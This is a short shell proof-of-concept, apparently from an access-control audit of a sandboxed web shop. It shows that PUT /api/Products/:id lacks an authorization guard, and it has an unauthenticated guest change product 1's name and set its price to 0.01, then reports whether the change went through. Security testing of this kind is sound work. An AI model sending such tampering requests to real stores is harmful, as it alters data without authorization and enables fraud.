#!/bin/sh
# G07 — gate de PUT /api/Products/:id comentado no registro (server.ts:30), rota
# registrada sem guarda (server.ts:33). Guest, sem token, altera qualquer produto.
# ACCESS.md E005: PUT deve ser deny para guest/authenticated/customer (admin-only).
set -u

BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"

echo "# Guest (sem Authorization, sem cookie) PUT $BASE/api/Products/1"
BODY='{"name":"G07-tampered","description":"changed by unauthenticated guest","price":0.01}'
RESP="$(curl -s -o /tmp/g07.body -w '%{http_code}' \
  -X PUT "$BASE/api/Products/1" \
  -H 'Content-Type: application/json' \
  --data "$BODY")"

echo "# HTTP $RESP"
cat /tmp/g07.body
echo

if [ "$RESP" = "200" ]; then
  NEWPRICE="$(jq -r '.data.price' /tmp/g07.body 2>/dev/null)"
  echo "# VULN: guest alterou o produto 1 sem autenticacao (price agora=$NEWPRICE)"
  exit 0
fi
if [ "$RESP" = "401" ] || [ "$RESP" = "403" ]; then
  echo "# defesa resistiu (PUT exigiu autorizacao)"
  exit 3
fi
echo "# resposta inesperada"
exit 1
